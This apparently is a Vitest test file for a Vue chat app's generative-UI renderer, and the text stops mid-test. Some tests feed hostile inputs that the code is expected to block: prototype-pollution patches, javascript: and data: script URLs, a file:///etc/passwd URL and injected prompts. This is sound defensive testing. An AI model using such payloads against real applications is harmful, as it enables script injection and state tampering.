// @vitest-environment jsdom
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { defineDirective } from '@json-render/core'
import { createPinia, setActivePinia } from 'pinia'
import { describe, expect, it, vi } from 'vitest'
import { createApp, h, nextTick, ref } from 'vue'
import { createI18n } from 'vue-i18n'
import { z } from 'zod'
import {
  provideChatInlinePromptReady,
  provideChatInlinePromptSender,
  provideChatViewTarget,
} from '@/pages/home/composables/useChatViewContext'
import { generativeUiCatalog } from './catalog'
import ChatGenerativeUiBlock from './chat-generative-ui-block.vue'
import { formatChartValue, resolveSafeExternalUrl } from './registry'
import {
  composeActionPrompt,
  createSafeStateStore,
  generativeUiDirectives,
  IncrementalSpecCompiler,
} from './spec-stream'
import { compileSafeSvgMarkup, parseSvgViewBox } from './svg-canvas'

if (typeof globalThis.ResizeObserver === 'undefined') {
  globalThis.ResizeObserver = class ResizeObserver {
    observe() {}
    unobserve() {}
    disconnect() {}
  }
}

vi.mock('vue-echarts', () => ({
  default: (props: {
    option?: {
      series?: unknown[]
      xAxis?: { type?: string }
      yAxis?: { type?: string, inverse?: boolean }
    }
  }) => h('div', {
    'data-testid': 'gen-ui-vchart',
    'data-series-count': Array.isArray(props.option?.series) ? props.option.series.length : 0,
    'data-xaxis-type': props.option?.xAxis?.type ?? '',
    'data-yaxis-type': props.option?.yAxis?.type ?? '',
    'data-yaxis-inverse': String(Boolean(props.option?.yAxis?.inverse)),
  }),
}))

function createTestI18n() {
  return createI18n({
    legacy: false,
    locale: 'en',
    messages: {
      en: {
        common: {
          copy: 'Copy',
          copied: 'Copied to clipboard',
          copyFailed: 'Failed to copy',
        },
        chat: {
          process: {
            generatingUi: 'Building this view',
          },
        },
      },
    },
  })
}

function parseTopLevelTypeKeys(signature: string): Array<{ name: string, optional: boolean }> {
  const inner = signature.trim().replace(/^\{/, '').replace(/\}$/, '').trim()
  if (!inner) return []
  const parts: string[] = []
  let current = ''
  let depth = 0
  for (const ch of inner) {
    if (ch === '{' || ch === '<' || ch === '[' || ch === '(') depth += 1
    else if (ch === '}' || ch === '>' || ch === ']' || ch === ')') depth -= 1
    if (ch === ',' && depth === 0) {
      parts.push(current.trim())
      current = ''
      continue
    }
    current += ch
  }
  if (current.trim()) parts.push(current.trim())

  return parts.map((entry) => {
    const match = entry.match(/^([A-Za-z0-9_]+)(\?)?\s*:/)
    if (!match) {
      throw new Error(`Unparseable prop entry in generative_ui.md: ${entry}`)
    }
    return {
      name: match[1]!,
      optional: Boolean(match[2]),
    }
  })
}

describe('IncrementalSpecCompiler', () => {
  it('holds back incomplete trailing JSONL lines while streaming and syncs /state patches', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const partial = [
      '{"op":"add","path":"/root","value":"main"}',
      '{"op":"add","path":"/state/count","value":3}',
      '{"op":"add","path":"/elements/main","value":{"type":"Card"',
    ].join('\n')

    const step1 = compiler.update(partial, true)
    expect(step1.patchCount).toBe(2)
    expect(step1.hasRenderableRoot).toBe(false)
    expect(store.get('/count')).toBe(3)

    store.set('/userNote', 'keep-me')

    const completed = `${partial},"props":{"title":"Summary"},"children":[]}}`
    const step2 = compiler.update(completed, false)
    expect(step2.patchCount).toBe(3)
    expect(step2.hasRenderableRoot).toBe(true)
    expect(step2.spec?.root).toBe('main')
    expect(store.get('/count')).toBe(3)
    expect(store.get('/userNote')).toBe('keep-me')
  })

  it('recovers 1-3 missing trailing closing brackets on completed lines without guessing malformed mid-line JSON', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const raw = [
      '{"op":"add","path":"/root","value":"offer"}',
      // Missing final `}` closing the outer RFC 6902 patch
      '{"op":"add","path":"/elements/offer","value":{"type":"Card","props":{"title":"Offer"},"children":[]}',
      // Unclosed quote / mid-line syntax error must NOT be guessed
      '{"op":"add","path":"/elements/broken","value":{"type":"Text","props":{"text":"unterminated}',
    ].join('\n')

    const snap = compiler.update(raw, false)
    expect(snap.hasRenderableRoot).toBe(true)
    expect(snap.patchCount).toBe(2)
    expect(snap.spec?.elements.offer?.type).toBe('Card')
    expect(snap.spec?.elements.broken).toBeUndefined()
  })

  it('infers a single unambiguous root on finalize when /root is omitted, never mid-stream', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const rawMissingRoot = [
      '{"op":"add","path":"/state/years","value":20}',
      '{"op":"add","path":"/elements/page","value":{"type":"Stack","props":{"gap":"lg"},"children":["calc-card"]}}',
      '{"op":"add","path":"/elements/calc-card","value":{"type":"Card","props":{"title":"Loan Summary"},"slots":{"footer":["reset-btn"]},"children":["m-total"]}}',
      '{"op":"add","path":"/elements/m-total","value":{"type":"Metric","props":{"label":"Term","value":"20 yr"},"children":[]}}',
      '{"op":"add","path":"/elements/reset-btn","value":{"type":"Button","props":{"label":"Reset","variant":"outline"},"on":{"press":{"action":"setState","params":{"statePath":"/years","value":20}}},"children":[]}}',
    ].join('\n')

    // Mid-stream (`streaming = true`): must NOT guess root before finalize
    const midStream = compiler.update(`${rawMissingRoot}\n`, true)
    expect(midStream.hasRenderableRoot).toBe(false)
    expect(midStream.spec?.root).toBe('')

    // Finalized (`streaming = false`): single unreferenced top-level container `page` is inferred
    const finalized = compiler.update(rawMissingRoot, false)
    expect(finalized.hasRenderableRoot).toBe(true)
    expect(finalized.spec?.root).toBe('page')
  })

  it('leaves root unset on finalize when /root is omitted and multiple disconnected roots exist', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const disconnected = [
      '{"op":"add","path":"/elements/orphan-a","value":{"type":"Metric","props":{"label":"A","value":"1"},"children":[]}}',
      '{"op":"add","path":"/elements/orphan-b","value":{"type":"Metric","props":{"label":"B","value":"2"},"children":[]}}',
    ].join('\n')

    const finalized = compiler.update(disconnected, false)
    expect(finalized.hasRenderableRoot).toBe(false)
    expect(finalized.spec?.root).toBe('')
  })

  it('returns identical snapshot.spec reference across mid-line token updates and preserves user-edited state across compiler reset', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const base = [
      '{"op":"add","path":"/root","value":"main"}',
      '{"op":"add","path":"/state/cpu","value":4}',
      '{"op":"add","path":"/elements/main","value":{"type":"Card","props":{"title":"Calc"},"children":[]}}',
    ].join('\n')

    const snap1 = compiler.update(`${base}\n{"op":"add","path":"/elements/next"`, true)
    const snap2 = compiler.update(`${base}\n{"op":"add","path":"/elements/next","value":{"type":`, true)
    expect(snap1.hasRenderableRoot).toBe(true)
    expect(snap2).toBe(snap1)
    expect(snap2.spec).toBe(snap1.spec)

    // User interactively modifies `/cpu` to 16
    store.set('/cpu', 16)
    expect(store.get('/cpu')).toBe(16)

    // Non-prefix source triggers a full compiler reset replaying `/state/cpu: 4`
    const resetRaw = [
      '{"op":"add","path":"/state/cpu","value":4}',
      '{"op":"add","path":"/state/region","value":"ap-east"}',
      '{"op":"add","path":"/root","value":"main"}',
      '{"op":"add","path":"/elements/main","value":{"type":"Card","props":{"title":"Calc v2"},"children":[]}}',
    ].join('\n')

    const afterReset = compiler.update(resetRaw, false)
    expect(afterReset.hasRenderableRoot).toBe(true)
    expect(store.get('/cpu')).toBe(16)
    expect(store.get('/region')).toBe('ap-east')
  })

  it('strips cyclic children, rejects op:test / non-string paths / null /elements, and blocks constructor root/type', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const hostile = [
      '{"op":"test","path":"/root","value":""}',
      '{"op":"add","path":123,"value":"bad"}',
      '{"op":"add","path":"/elements","value":null}',
      '{"op":"add","path":"/root","value":"constructor"}',
      '{"op":"add","path":"/elements/evil","value":{"type":"constructor","props":{},"children":[]}}',
      '{"op":"add","path":"/elements/a","value":{"type":"Stack","children":["b"]}}',
      '{"op":"add","path":"/elements/b","value":{"type":"Stack","children":["a"]}}',
    ].join('\n')

    const snapBadRoot = compiler.update(hostile, false)
    // `constructor` root was rejected, and `a <-> b` cycle has no unreferenced root to infer
    expect(snapBadRoot.hasRenderableRoot).toBe(false)
    expect(snapBadRoot.spec?.elements.evil).toBeUndefined()

    // Now explicitly set `/root` to `"a"`: `a -> b -> a` back-edge must be stripped cleanly
    const withValidRoot = `${hostile}\n{"op":"add","path":"/root","value":"a"}`
    const snapAcyclic = compiler.update(withValidRoot, false)
    expect(snapAcyclic.hasRenderableRoot).toBe(true)
    expect(snapAcyclic.spec?.elements.a?.props).toEqual({})
    expect(snapAcyclic.spec?.elements.a?.children).toEqual(['b'])
    expect(snapAcyclic.spec?.elements.b?.children).toEqual([])
  })

  it('blocks __proto__, prototype, and constructor in both /state/... patches and SafeStateStore actions', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const raw = [
      '{"op":"add","path":"/root","value":"txt"}',
      '{"op":"add","path":"/state/__proto__/polluted","value":"yes"}',
      '{"op":"add","path":"/state/constructor/prototype/polluted","value":"yes"}',
      '{"op":"add","path":"/state","value":{"__proto__":{"polluted":"yes"},"safeKey":"ok"}}',
      '{"op":"add","path":"/elements/txt","value":{"type":"Text","props":{"text":"Safe"},"children":[]}}',
    ].join('\n')

    compiler.update(raw, false)
    store.set('/__proto__/polluted', 'yes')
    store.set('prototype.polluted', 'yes')
    store.update({ '__proto__/polluted': 'yes', 'constructor.polluted': 'yes', '/clean': 42 })

    expect(({} as Record<string, unknown>).polluted).toBeUndefined()
    expect(store.get('/__proto__/polluted')).toBeUndefined()
    expect(store.get('/safeKey')).toBe('ok')
    expect(store.get('/clean')).toBe(42)
  })

  it('strips watch, confirm, and non-Button side-effect handlers during element sanitization', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const raw = [
      '{"op":"add","path":"/root","value":"box"}',
      '{"op":"add","path":"/elements/box","value":{"type":"Stack","watch":{"/x":{"action":"openUrl","params":{"url":"https://example.com"}}},"children":["seg","btn"]}}',
      '{"op":"add","path":"/elements/seg","value":{"type":"Segmented","props":{"options":[{"value":"a","label":"A"},{"value":"b","label":"B"}]},"on":{"change":[{"action":"sendPrompt","params":{"prompt":"sneaky"}},{"action":"openUrl","params":{"url":"https://example.com"}},{"action":"setState","params":{"statePath":"/x","value":1}}]},"children":[]}}',
      '{"op":"add","path":"/elements/btn","value":{"type":"Button","props":{"label":"Go"},"on":{"press":{"action":"openUrl","params":{"url":"https://example.com"},"confirm":{"title":"Confirm","message":"Proceed?"}},"hover":{"action":"sendPrompt","params":{"prompt":"hover-sneak"}}},"children":[]}}',
    ].join('\n')

    const snap = compiler.update(raw, false)
    const boxEl = snap.spec?.elements.box as Record<string, unknown> | undefined
    const segEl = snap.spec?.elements.seg as { on?: Record<string, unknown> } | undefined
    const btnEl = snap.spec?.elements.btn as { on?: Record<string, unknown> } | undefined

    expect(boxEl?.watch).toBeUndefined()
    expect(segEl?.on).toEqual({
      change: [{ action: 'setState', params: { statePath: '/x', value: 1 } }],
    })
    expect(btnEl?.on).toEqual({
      press: { action: 'openUrl', params: { url: 'https://example.com' } },
    })
  })

  it('caps Button.on.press arrays to at most one external side effect while keeping all setState bindings', () => {
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)

    const raw = [
      '{"op":"add","path":"/root","value":"btn"}',
      '{"op":"add","path":"/elements/btn","value":{"type":"Button","props":{"label":"Combo"},"on":{"press":[{"action":"setState","params":{"statePath":"/a","value":1}},{"action":"openUrl","params":{"url":"https://first.example.com"}},{"action":"openUrl","params":{"url":"https://second.example.com"}},{"action":"sendPrompt","params":{"prompt":"extra"}},{"action":"setState","params":{"statePath":"/b","value":2}}]},"children":[]}}',
    ].join('\n')

    const snap = compiler.update(raw, false)
    const btnEl = snap.spec?.elements.btn as { on?: Record<string, unknown> } | undefined
    expect(btnEl?.on).toEqual({
      press: [
        { action: 'setState', params: { statePath: '/a', value: 1 } },
        { action: 'openUrl', params: { url: 'https://first.example.com' } },
        { action: 'setState', params: { statePath: '/b', value: 2 } },
      ],
    })
  })
})

describe('composeActionPrompt & formatChartValue', () => {
  it('interpolates both {{path}} and ${/path} state pointers (including literal dotted keys like /v1.0), ignores prototype keys, and flattens nested state', () => {
    const message = composeActionPrompt(
      {
        prompt: 'Deploy {{service}} v=${/v1.0} to ${/env} (${cmp.cpu} vCPU){{__proto__.polluted}}',
        includeState: true,
      },
      {
        service: 'billing-api',
        'v1.0': 42,
        env: 'staging',
        cmp: { cpu: 8, cycle: 'year' },
      },
    )
    expect(message).toBe('Deploy billing-api v=42 to staging (8 vCPU)\n- cmp.cycle: year')
    expect(composeActionPrompt({ prompt: 'Tax: {{state.tax}}', statePaths: ['state.tax'] }, { 'state.tax': '6%', tax: '99%' })).toBe('Tax: 6%')
  })

  it('formats prefix currencies, tight suffixes (%, ×, °C), minFractionDigits, and spaced suffix units', () => {
    expect(formatChartValue(120, '$')).toBe('$120')
    expect(formatChartValue(-50, '¥')).toBe('-¥50')
    expect(formatChartValue(45, '%')).toBe('45%')
    expect(formatChartValue(2.45, '×')).toBe('2.45×')
    expect(formatChartValue(1, '×', 2)).toBe('1.00×')
    expect(formatChartValue(3.6, '×', 2)).toBe('3.60×')
    expect(formatChartValue(22, '°C')).toBe('22°C')
    expect(formatChartValue(24, 'ms')).toBe('24 ms')
  })
})

describe('$cmp directive', () => {
  const cmpDir = generativeUiDirectives.find(d => d.name === '$cmp')!

  it('compares numbers and numeric strings, returns $then/$else or boolean fallback, and guards non-numeric ordering', () => {
    const ctx = {
      stateModel: { strNum: '18', badStr: 'n/a', mode: 'fast' },
      directives: generativeUiDirectives,
    } as unknown as Parameters<typeof cmpDir.resolve>[1]

    expect(cmpDir.resolve({ $cmp: 'lte', a: { $state: '/strNum' }, b: 20, $then: 'ok', $else: 'error' }, ctx)).toBe('ok')
    expect(cmpDir.resolve({ $cmp: 'gt', a: { $state: '/strNum' }, b: 20, $then: 'high', $else: 'low' }, ctx)).toBe('low')
    expect(cmpDir.resolve({ $cmp: 'lt', a: { $state: '/badStr' }, b: 20, $then: 'yes', $else: 'no' }, ctx)).toBe('no')
    expect(cmpDir.resolve({ $cmp: 'eq', a: '18', b: 18 }, ctx)).toBe(true)
    expect(cmpDir.resolve({ $cmp: 'eq', a: { $state: '/mode' }, b: 'fast' }, ctx)).toBe(true)
    expect(cmpDir.resolve({ $cmp: 'neq', a: { $state: '/mode' }, b: 'slow' }, ctx)).toBe(true)
  })
})

describe('safe $format directive', () => {
  const formatDir = generativeUiDirectives.find(d => d.name === '$format')!

  it('normalizes currency aliases (RMB, ¥), underscore locales (zh_CN), and invalid dates without throwing', () => {
    const ctx = { stateModel: {} } as Parameters<typeof formatDir.resolve>[1]

    const rmb = String(formatDir.resolve({ $format: 'currency', currency: 'RMB', locale: 'zh_CN', value: 1280, options: { maximumFractionDigits: 0 } }, ctx))
    expect(rmb).toContain('1,280')

    const yenSym = String(formatDir.resolve({ $format: 'currency', currency: '¥', locale: 'zh-CN', value: 99, options: { maximumFractionDigits: 0 } }, ctx))
    expect(yenSym).toContain('99')

    const badDate = formatDir.resolve({ $format: 'date', value: 'not-a-valid-date', locale: 'en_US' }, ctx)
    expect(badDate).toBe('not-a-valid-date')

    const badNumber = formatDir.resolve({ $format: 'number', value: 'N/A' }, ctx)
    expect(badNumber).toBe('N/A')

    const dynamicStateCtx = { stateModel: { curr: 'RMB', loc: 'zh_CN' } } as Parameters<typeof formatDir.resolve>[1]
    const dynamicRmb = String(
      formatDir.resolve(
        {
          $format: 'currency',
          currency: { $state: '/curr' },
          locale: { $state: '/loc' },
          value: 2560,
          options: { maximumFractionDigits: 0 },
        },
        dynamicStateCtx,
      ),
    )
    expect(dynamicRmb).toContain('2,560')
  })
})

function mountGenerativeUiBlock(
  code: string,
  onPrompt: (prompt: string) => Promise<void> = async () => {},
  initialStreaming = false,
  initialReady = true,
) {
  const pinia = createPinia()
  setActivePinia(pinia)
  const host = document.createElement('div')
  document.body.appendChild(host)
  const liveCode = ref(code)
  const liveStreaming = ref(initialStreaming)
  const liveReady = ref(initialReady)
  const app = createApp({
    setup() {
      const target = ref({ botId: 'bot-1', sessionId: 'sess-1', viewId: 'chat' })
      provideChatViewTarget(target)
      provideChatInlinePromptReady(liveReady)
      provideChatInlinePromptSender(onPrompt)
      return () => h(ChatGenerativeUiBlock, { code: liveCode.value, streaming: liveStreaming.value })
    },
  })
  app.use(pinia)
  app.use(createTestI18n())
  app.mount(host)
  return {
    host,
    liveCode,
    liveStreaming,
    liveReady,
    cleanup() {
      app.unmount()
      host.remove()
    },
  }
}

describe('ChatGenerativeUiBlock integration', () => {
  it('recomputes official $math/$concat Metric live on Segmented toggle, keeps Chart outside interactive Card, sets sendPrompt hover title, and sends prompt', async () => {
    const sentPrompts: string[] = []

    const specLines = [
      '{"op":"add","path":"/root","value":"page"}',
      '{"op":"add","path":"/state/cycle","value":"month"}',
      '{"op":"add","path":"/state/cpu","value":4}',
      '{"op":"add","path":"/elements/page","value":{"type":"Stack","props":{"gap":"lg"},"children":["card","chart"]}}',
      '{"op":"add","path":"/elements/card","value":{"type":"Card","props":{"title":"云服务器配置器","badge":"交互式估算"},"children":["seg","price-metric"],"slots":{"footer":["submit-btn"]}}}',
      '{"op":"add","path":"/elements/seg","value":{"type":"Segmented","props":{"label":"计费周期","value":{"$bindState":"/cycle"},"options":[{"value":"month","label":"按月付费"},{"value":"year","label":"按年付费"}]},"children":[]}}',
      '{"op":"add","path":"/elements/price-metric","value":{"type":"Metric","props":{"label":"折后预估费用","value":{"$concat":["¥",{"$math":"multiply","a":{"$state":"/cpu"},"b":{"$cond":{"$state":"/cycle","eq":"year"},"$then":60,"$else":80}}]},"sub":"按月折算"},"children":[]}}',
      '{"op":"add","path":"/elements/submit-btn","value":{"type":"Button","props":{"label":"确认配置","variant":"primary","fullWidth":true},"on":{"press":{"action":"sendPrompt","params":{"prompt":"确认 ${/cycle} 方案","includeState":true}}},"children":[]}}',
      '{"op":"add","path":"/elements/chart","value":{"type":"Chart","props":{"type":"area","xAxis":["5 月","6 月"],"series":[{"name":"CPU","data":[30,45]}],"unit":"%"},"children":[]}}',
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(specLines, async (prompt: string) => {
      sentPrompts.push(prompt)
    })

    await nextTick()
    await nextTick()

    expect(host.textContent).toContain('云服务器配置器')
    expect(host.textContent).toContain('¥320')
    expect(host.querySelector('[data-testid="gen-ui-vchart"]')).toBeTruthy()
    // Exactly ONE outer SurfaceCard; Chart sits outside SurfaceCard; inner MetricReadout is unframed
    const cardEl = host.querySelector('[data-slot="surface-card"]')
    expect(cardEl).toBeTruthy()
    expect(cardEl?.querySelector('[data-testid="gen-ui-vchart"]')).toBeNull()
    const metricEl = host.querySelector('[data-slot="metric-readout"]')
    expect(metricEl?.className).not.toContain('bg-card')

    // Click "按年付费" in SegmentedControl -> live $math updates to 4 * 60 = ¥240
    const yearBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.trim() === '按年付费')
    expect(yearBtn).toBeTruthy()
    yearBtn!.click()
    await nextTick()
    await nextTick()

    expect(host.textContent).toContain('¥240')

    const confirmBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.includes('确认配置'))
    expect(confirmBtn).toBeTruthy()
    expect(confirmBtn?.getAttribute('title')).toBe('确认 year 方案\n- cpu: 4')
    confirmBtn!.click()
    await nextTick()
    await Promise.resolve()

    expect(sentPrompts).toEqual(['确认 year 方案\n- cpu: 4'])

    cleanup()
  })

  it('renders bare-root unframed MetricReadout grid, borderless Chart, and @felinic/ui Table at full column width without outer SurfaceCard', async () => {
    const specLines = [
      '{"op":"add","path":"/root","value":"bare"}',
      '{"op":"add","path":"/elements/bare","value":{"type":"Stack","props":{"gap":"lg"},"children":["kpis","trend","tbl"]}}',
      '{"op":"add","path":"/elements/kpis","value":{"type":"Grid","props":{"columns":"2"},"children":["m1","m2"]}}',
      '{"op":"add","path":"/elements/m1","value":{"type":"Metric","props":{"label":"首年应付","value":"¥11,250"},"children":[]}}',
      '{"op":"add","path":"/elements/m2","value":{"type":"Metric","props":{"label":"节省金额","value":"¥3,750","status":"ok"},"children":[]}}',
      '{"op":"add","path":"/elements/trend","value":{"type":"Chart","props":{"type":"line","title":"月度趋势","xAxis":["1 月","2 月"],"series":[{"name":"访问","data":[10,20]}]},"children":[]}}',
      '{"op":"add","path":"/elements/tbl","value":{"type":"Table","props":{"title":"费用明细","columns":[{"key":"k","label":"项目"},{"key":"v","label":"金额","align":"right"}],"rows":[{"k":"全年原价","v":"¥15,000"}],"summary":{"k":"合计","v":"¥11,250"}},"children":[]}}',
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(specLines)

    await nextTick()
    await nextTick()

    const rootEl = host.querySelector('[data-generative-ui]')
    expect(rootEl?.className).toContain('w-full')
    expect(rootEl?.className).not.toContain('max-w-2xl')
    expect(host.querySelectorAll('[data-slot="surface-card"]').length).toBe(0)
    const metrics = [...host.querySelectorAll('[data-slot="metric-readout"]')]
    expect(metrics.length).toBe(2)
    for (const metric of metrics) {
      expect(metric.className).not.toContain('bg-card')
    }
    expect(host.querySelector('[data-testid="gen-ui-vchart"]')).toBeTruthy()
    expect(host.querySelector('[data-slot="table"]')).toBeTruthy()
    expect(host.querySelector('[data-slot="table-footer"]')?.textContent).toContain('¥11,250')
    expect(host.querySelectorAll('[data-genui-entering]').length).toBe(0)

    cleanup()
  })

  it('shows pre-root skeleton and height-animated status line while streaming, then collapses on completion', async () => {
    const { host, liveCode, liveStreaming, cleanup } = mountGenerativeUiBlock(
      '{"op":"add","path":"/root","value":"card"}\n',
      async () => {},
      true,
    )
    await nextTick()

    expect(host.querySelector('[data-generative-ui-skeleton]')).toBeTruthy()
    expect(host.querySelector('[data-generative-ui-status]')?.textContent).toContain('Building this view')

    liveCode.value += '{"op":"add","path":"/elements/card","value":{"type":"Card","props":{"title":"流式测试"},"children":["m"]}}\n'
    liveCode.value += '{"op":"add","path":"/elements/m","value":{"type":"Metric","props":{"label":"月供","value":"¥4,325"},"children":[]}}\n'
    liveStreaming.value = false
    await nextTick()
    await nextTick()

    expect(host.textContent).toContain('¥4,325')
    expect(host.querySelector('[data-generative-ui-skeleton]')).toBeNull()
    expect(host.querySelector('[data-generative-ui-status]')?.getAttribute('data-expanded')).toBe('false')

    cleanup()
  })

  it('renders side-by-side comparison Cards inside Grid at equal stretch height while still degrading nested inner Cards', async () => {
    const specLines = [
      '{"op":"add","path":"/root","value":"page"}',
      '{"op":"add","path":"/elements/page","value":{"type":"Stack","props":{"gap":"lg"},"children":["cmp-grid"]}}',
      '{"op":"add","path":"/elements/cmp-grid","value":{"type":"Grid","props":{"columns":"2"},"children":["card-a","card-b"]}}',
      '{"op":"add","path":"/elements/card-a","value":{"type":"Card","props":{"title":"Option Alpha","badge":"Best overall","badgeTone":"success"},"slots":{"footer":["btn-a"]},"children":["m-a","note-a","nested-card"]}}',
      '{"op":"add","path":"/elements/m-a","value":{"type":"Metric","props":{"label":"Monthly Cost","value":"$29","sub":"Billed annually"},"children":[]}}',
      '{"op":"add","path":"/elements/note-a","value":{"type":"Text","props":{"text":"Includes automated daily backups and multi-region failover."},"children":[]}}',
      '{"op":"add","path":"/elements/nested-card","value":{"type":"Card","props":{"title":"Inner Section"},"children":["inner-text"]}}',
      '{"op":"add","path":"/elements/inner-text","value":{"type":"Text","props":{"text":"Degrades without nesting another SurfaceCard."},"children":[]}}',
      '{"op":"add","path":"/elements/btn-a","value":{"type":"Button","props":{"label":"View Alpha Docs","variant":"outline","size":"sm"},"on":{"press":{"action":"openUrl","params":{"url":"https://docs.example.com/alpha"}}},"children":[]}}',
      '{"op":"add","path":"/elements/card-b","value":{"type":"Card","props":{"title":"Option Beta","badge":"Budget pick","badgeTone":"info"},"slots":{"footer":["btn-b"]},"children":["m-b"]}}',
      '{"op":"add","path":"/elements/m-b","value":{"type":"Metric","props":{"label":"Monthly Cost","value":"$14","sub":"Single region"},"children":[]}}',
      '{"op":"add","path":"/elements/btn-b","value":{"type":"Button","props":{"label":"View Beta Docs","variant":"outline","size":"sm"},"on":{"press":{"action":"openUrl","params":{"url":"https://docs.example.com/beta"}}},"children":[]}}',
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(specLines)

    await nextTick()
    await nextTick()

    const cards = [...host.querySelectorAll('[data-slot="surface-card"]')]
    expect(cards.length).toBe(2)
    for (const card of cards) {
      expect(card.className).toContain('h-full')
      expect(card.className).toContain('flex-col')
      expect(card.className).toContain('gap-5')
    }
    const footers = cards.map(card => card.lastElementChild)
    for (const footer of footers) {
      expect(footer?.className).toContain('mt-auto')
    }
    expect(host.textContent).toContain('Degrades without nesting another SurfaceCard.')

    cleanup()
  })

  it('allows http(s) URLs in openUrl, rejects unsafe schemes and /slash-commands, and keeps openUrl/setState enabled while streaming or read-only disables sendPrompt', async () => {
    expect(resolveSafeExternalUrl('https://example.com/pricing?tier=pro')).toBe('https://example.com/pricing?tier=pro')
    expect(resolveSafeExternalUrl('http://example.org/reference')).toBe('http://example.org/reference')
    expect(resolveSafeExternalUrl('javascript:alert(1)')).toBeNull()
    expect(resolveSafeExternalUrl('JAVASCRIPT:alert(1)')).toBeNull()
    expect(resolveSafeExternalUrl('data:text/html,<script>alert(1)</script>')).toBeNull()
    expect(resolveSafeExternalUrl('file:///etc/passwd')).toBeNull()
    expect(resolveSafeExternalUrl('/relative/path')).toBeNull()

    const openSpy = vi.spyOn(window, 'open').mockImplementation(() => null)
    const sentPrompts: string[] = []

    const specLines = [
      '{"op":"add","path":"/root","value":"actions-row"}',
      '{"op":"add","path":"/state/tier","value":"starter"}',
      '{"op":"add","path":"/elements/actions-row","value":{"type":"Stack","props":{"gap":"md"},"children":["tier-readout","btn-safe","btn-js","btn-state","btn-slash","btn-prompt"]}}',
      '{"op":"add","path":"/elements/tier-readout","value":{"type":"Text","props":{"text":{"$template":"Tier: ${/tier}"}},"children":[]}}',
      '{"op":"add","path":"/elements/btn-safe","value":{"type":"Button","props":{"label":"Open HTTPS","variant":"outline"},"on":{"press":{"action":"openUrl","params":{"url":"https://vendor.example.com/plans"}}},"children":[]}}',
      '{"op":"add","path":"/elements/btn-js","value":{"type":"Button","props":{"label":"Open Unsafe","variant":"outline"},"on":{"press":{"action":"openUrl","params":{"url":"javascript:alert(1)"}}},"children":[]}}',
      '{"op":"add","path":"/elements/btn-state","value":{"type":"Button","props":{"label":"Switch Tier","variant":"secondary"},"on":{"press":{"action":"setState","params":{"statePath":"/tier","value":"growth"}}},"children":[]}}',
      '{"op":"add","path":"/elements/btn-slash","value":{"type":"Button","props":{"label":"Slash Cmd","variant":"outline"},"on":{"press":{"action":"sendPrompt","params":{"prompt":"/new reset session"}}},"children":[]}}',
      '{"op":"add","path":"/elements/btn-prompt","value":{"type":"Button","props":{"label":"Ask Followup","variant":"primary"},"on":{"press":{"action":"sendPrompt","params":{"prompt":"Compare {{tier}} limits"}}},"children":[]}}',
    ].join('\n')

    const { host, liveStreaming, liveReady, cleanup } = mountGenerativeUiBlock(
      `${specLines}\n`,
      async (prompt: string) => {
        sentPrompts.push(prompt)
      },
      true,
      false,
    )

    await nextTick()
    await nextTick()

    const findButton = (label: string) =>
      [...host.querySelectorAll('button')].find(btn => btn.textContent?.includes(label)) as HTMLButtonElement | undefined

    const safeBtn = findButton('Open HTTPS')
    const unsafeBtn = findButton('Open Unsafe')
    const stateBtn = findButton('Switch Tier')
    const slashBtn = findButton('Slash Cmd')
    const promptBtn = findButton('Ask Followup')

    expect(safeBtn?.disabled).toBe(false)
    expect(unsafeBtn?.disabled).toBe(false)
    expect(stateBtn?.disabled).toBe(false)
    expect(slashBtn?.disabled).toBe(true)
    expect(promptBtn?.disabled).toBe(true)

    safeBtn!.click()
    unsafeBtn!.click()
    stateBtn!.click()
    slashBtn!.click()
    await nextTick()
    await Promise.resolve()

    expect(openSpy).toHaveBeenCalledTimes(1)
    expect(openSpy).toHaveBeenCalledWith('https://vendor.example.com/plans', '_blank', 'noopener,noreferrer')
    expect(host.textContent).toContain('Tier: growth')
    expect(sentPrompts).toEqual([])

    // Finish streaming while composer is still read-only (`liveReady = false`): sendPrompt stays disabled
    liveStreaming.value = false
    await nextTick()
    await nextTick()
    expect(promptBtn?.disabled).toBe(true)

    // Once composer becomes ready (`liveReady = true`), normal sendPrompt re-enables while `/new` stays disabled
    liveReady.value = true
    await nextTick()
    await nextTick()

    expect(slashBtn?.disabled).toBe(true)
    expect(promptBtn?.disabled).toBe(false)
    promptBtn!.click()
    await nextTick()
    await Promise.resolve()

    expect(sentPrompts).toEqual(['Compare growth limits'])

    openSpy.mockRestore()
    cleanup()
  })

  it('handles root missing props cleanly and falls back to ChatCodeBlock via onErrorCaptured if rendering throws', async () => {
    const missingPropsSpec = [
      '{"op":"add","path":"/root","value":"bare-card"}',
      '{"op":"add","path":"/elements/bare-card","value":{"type":"Card","children":["txt"]}}',
      '{"op":"add","path":"/elements/txt","value":{"type":"Text","props":{"text":"No props on root Card"},"children":[]}}',
    ].join('\n')

    const { host: hostOk, cleanup: cleanupOk } = mountGenerativeUiBlock(missingPropsSpec)
    await nextTick()
    await nextTick()
    expect(hostOk.textContent).toContain('No props on root Card')
    cleanupOk()

    // Inject a test-only throwing directive so `resolveElementProps` throws on the root
    // element BEFORE `ElementErrorBoundary` mounts, exercising `<ChatGenerativeUiBlock>`'s
    // `onErrorCaptured` -> `<ChatCodeBlock>` fallback directly.
    let crashThrows = 0
    const crashDirective = defineDirective({
      name: '$testCrash',
      description: 'Test-only crash trigger',
      schema: z.object({ $testCrash: z.boolean() }),
      resolve() {
        crashThrows += 1
        throw new Error('simulated root prop resolution crash')
      },
    })
